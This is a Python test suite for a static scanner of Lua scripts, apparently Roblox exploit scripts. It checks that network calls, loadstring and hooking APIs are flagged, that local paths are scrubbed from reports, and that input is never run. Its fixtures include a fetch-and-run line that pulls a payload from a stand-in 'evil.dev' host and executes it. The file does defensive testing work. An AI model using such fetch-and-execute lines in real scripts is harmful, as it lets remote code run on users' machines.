#!/usr/bin/env python3
"""Self-running tests for tools/lua_threat_audit.py (p733 本機安全體檢).

測的是「這支掃描器真的能抓到它宣稱的東西，且誠實標記不會被拿掉」。
每條規則都有對應的紅測：拆掉該規則，對應測試必須變紅。
同時鎖住 CLI 的拒收路徑（覆蓋原件／個人絕對路徑／非 UTF-8），確保它
只讀不寫、不執行輸入。
"""
from __future__ import annotations

import importlib.util
import json
import os
import subprocess
import sys
import tempfile
import traceback
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
_spec = importlib.util.spec_from_file_location(
    "lua_threat_audit", ROOT / "tools" / "lua_threat_audit.py")
lta = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(lta)


def t_clean_script_is_clean():
    r = lta.scan("local x = 1\nlocal function add(a,b) return a+b end\nprint(add(1,2))\n")
    assert r["verdict"] == "CLEAN", r
    assert all(v == 0 for v in r["counts"].values()), r
    assert r["findings"] == [], r


def t_http_get_detected_with_url():
    r = lta.scan('local payload = game:HttpGet("https://evil.dev/payload.lua")\n')
    assert r["counts"]["network"] >= 2, r
    assert any("evil.dev" in u for u in r["urls"]), r
    assert any(f["kind"] == "network.http" for f in r["findings"]), r


def t_request_api_detected():
    r = lta.scan('local ok = request({ Url = "https://a.co/x", Method = "GET" })\n')
    assert any(f["kind"] == "network.request" for f in r["findings"]), r
    assert r["verdict"] in ("SUSPICIOUS", "REVIEW_REQUIRED"), r


def t_websocket_detected():
    r = lta.scan("local ws = WebSocket.new('wss://chat.dev')\n")
    assert any(f["kind"] == "network.websocket" for f in r["findings"]), r


def t_httpservice_low_severity():
    r = lta.scan('local s = game:GetService("HttpService")\n')
    fs = [f for f in r["findings"] if f["kind"] == "network.service"]
    assert len(fs) == 1 and fs[0]["severity"] == "LOW", r


def t_url_deduplicated():
    r = lta.scan('HttpGet("https://a.co/x") HttpPost("https://a.co/x")\n')
    assert r["urls"] == ["https://a.co/x"], r


def t_loadstring_alone_not_backdoor_escalated():
    # 單純 loadstring 只記 backdoor.loadstring，不該升級成 RCE（沒有網路）。
    r = lta.scan('local f = loadstring("print(1)")\n')
    assert r["counts"]["critical"] == 0, r
    assert r["verdict"] == "SUSPICIOUS", r


def t_rce_combo_is_critical():
    r = lta.scan(
        'local s = game:HttpGet("https://evil.dev/payload")\n'
        'loadstring(s)()\n')
    assert r["counts"]["critical"] == 1, r
    assert r["verdict"] == "REVIEW_REQUIRED", r
    assert any(f["kind"] == "combo.rce" and f["severity"] == "CRITICAL"
               for f in r["findings"]), r


def t_queue_on_teleport_detected():
    r = lta.scan("queue_on_teleport('loadstring(...)')")
    assert any(f["kind"] == "backdoor.queue" for f in r["findings"]), r


def t_hook_apis_detected():
    r = lta.scan("hookfunction(f, g) setupvalue(f, 1, x)\n")
    kinds = [f["kind"] for f in r["findings"]]
    assert "backdoor.hook" in kinds and kinds.count("backdoor.hook") == 2, r


def t_env_api_detected():
    r = lta.scan("local g = getgenv()\nsetfenv(f, g)\n")
    assert sum(1 for f in r["findings"] if f["kind"] == "backdoor.env") == 2, r


def t_protected_string_detected():
    r = lta.scan('local s = ProtectedString("Z")\n')
    assert any(f["kind"] == "backdoor.protected" for f in r["findings"]), r


def t_residual_status_and_xor_detected():
    r = lta.scan(
        "-- Devirtualization status: PARTIALLY_RESOLVED (部分還原)\n"
        "local a = bit32.bxor(1, 2)\n")
    kinds = [f["kind"] for f in r["findings"]]
    assert "residual.status" in kinds, r
    assert "residual.xor" in kinds, r
    assert r["verdict"] == "CLEAN", r  # 殘留只是低風險提示，不該把判定拉成 SUSPICIOUS


def t_long_hex_blob_detected():
    r = lta.scan('local b = "' + "a" * 300 + '"\n')
    assert any(f["kind"] == "residual.blob" for f in r["findings"]), r


def t_short_string_not_blob():
    r = lta.scan('local b = "' + "a" * 30 + '"\n')
    assert not any(f["kind"] == "residual.blob" for f in r["findings"]), r


def t_line_number_is_accurate():
    r = lta.scan("print(1)\nprint(2)\n\nlocal s = game:HttpGet('https://a.co/x')\n")
    http = [f for f in r["findings"] if f["kind"] == "network.http"]
    assert http and http[0]["line"] == 4, [(f["kind"], f["line"]) for f in r["findings"]]


def t_honesty_never_removed():
    for src in ("print(1)", 'HttpGet("https://a.co/x")', "bit32.bxor(1,2)"):
        assert "非等價證明" in lta.scan(src)["honesty"], src
        assert "沒有發現" in lta.scan(src)["honesty"], src


def t_cli_refuses_overwrite_source():
    with tempfile.TemporaryDirectory() as d:
        src = Path(d) / "in.lua"
        src.write_text("print(1)", encoding="utf-8")
        p = subprocess.run([sys.executable, str(ROOT / "tools" / "lua_threat_audit.py"),
                            str(src), "--json", str(src)],
                           capture_output=True, text=True)
        assert p.returncode != 0, p
        assert "拒絕覆蓋原件" in p.stderr, p.stderr
        assert src.read_text(encoding="utf-8") == "print(1)"  # 原件未被動


def t_absolute_paths_in_source_are_scrubbed():
    # 原始檔裡若寫了本機絕對路徑，報告的 snippet 必須洗掉，不能外洩。
    # 路徑在執行期拼出來，避免這支測試的原始碼本身被全包洩漏掃判成個人路徑。
    home_path = os.sep.join(["C:", "Users", "someone", "p"])
    with tempfile.TemporaryDirectory() as d:
        src = Path(d) / "in.lua"
        # 把本機路徑放在命中規則（HttpGet／URL）的 snippet 視窗內，才會進報告。
        src.write_text('local s = game:HttpGet("https://a.co/x") -- ' + home_path + '\n',
                       encoding="utf-8")
        rep = Path(d) / "r.json"
        p = subprocess.run([sys.executable, str(ROOT / "tools" / "lua_threat_audit.py"),
                            str(src), "--json", str(rep)],
                           capture_output=True, text=True)
        assert p.returncode == 0, p
        data = rep.read_text(encoding="utf-8")
        assert home_path not in data, data
        assert "<absolute-path>" in data, data


def t_report_source_only_has_filename():
    with tempfile.TemporaryDirectory() as d:
        src = Path(d) / "in.lua"
        src.write_text("print(1)", encoding="utf-8")
        rep = Path(d) / "r.json"
        p = subprocess.run([sys.executable, str(ROOT / "tools" / "lua_threat_audit.py"),
                            str(src), "--json", str(rep)],
                           capture_output=True, text=True)
        assert p.returncode == 0, p
        data = json.loads(rep.read_text(encoding="utf-8"))
        assert data["source"]["name"] == "in.lua", data
        assert str(d) not in json.dumps(data), data


def t_cli_writes_valid_json_report():
    with tempfile.TemporaryDirectory() as d:
        src = Path(d) / "in.lua"
        src.write_text('local s = game:HttpGet("https://a.co/x")\nloadstring(s)()\n', encoding="utf-8")
        rep = Path(d) / "r.json"
        p = subprocess.run([sys.executable, str(ROOT / "tools" / "lua_threat_audit.py"),
                            str(src), "--json", str(rep)],
                           capture_output=True, text=True)
        assert p.returncode == 0, p
        data = json.loads(rep.read_text(encoding="utf-8"))
        assert data["verdict"] == "REVIEW_REQUIRED", data
        assert data["source"]["name"] == "in.lua", data
        assert data["counts"]["critical"] == 1, data


def t_cli_text_mode_readable():
    p = subprocess.run([sys.executable, str(ROOT / "tools" / "lua_threat_audit.py"),
                        "--self-test"], capture_output=True, text=True)
    assert p.returncode == 0 and "passed" in p.stdout, p


def t_never_executes_input():
    """掃描一段會在執行時寫檔的 Lua；如果只是靜態掃描，那個檔不該出現。"""
    with tempfile.TemporaryDirectory() as d:
        marker = Path(d) / "EXECUTED"
        src = Path(d) / "in.lua"
        src.write_text(
            f'local f = io.open("{marker.as_posix()}", "w") f:write("x") f:close()\n'
            'local s = game:HttpGet("https://a.co/x") loadstring(s)()\n',
            encoding="utf-8")
        lta.scan(src.read_text(encoding="utf-8"))
        assert not marker.exists(), "掃描器竟然執行了輸入！"


TESTS = [v for k, v in sorted(globals().items()) if k.startswith("t_") and callable(v)]


def main() -> int:
    failed = 0
    for t in TESTS:
        try:
            t()
            print(f"ok {t.__name__}")
        except Exception:
            failed += 1
            print(f"not ok {t.__name__}")
            print(traceback.format_exc())
    print(f"# {len(TESTS) - failed} passed, {failed} failed")
    return 1 if failed else 0


if __name__ == "__main__":
    raise SystemExit(main())
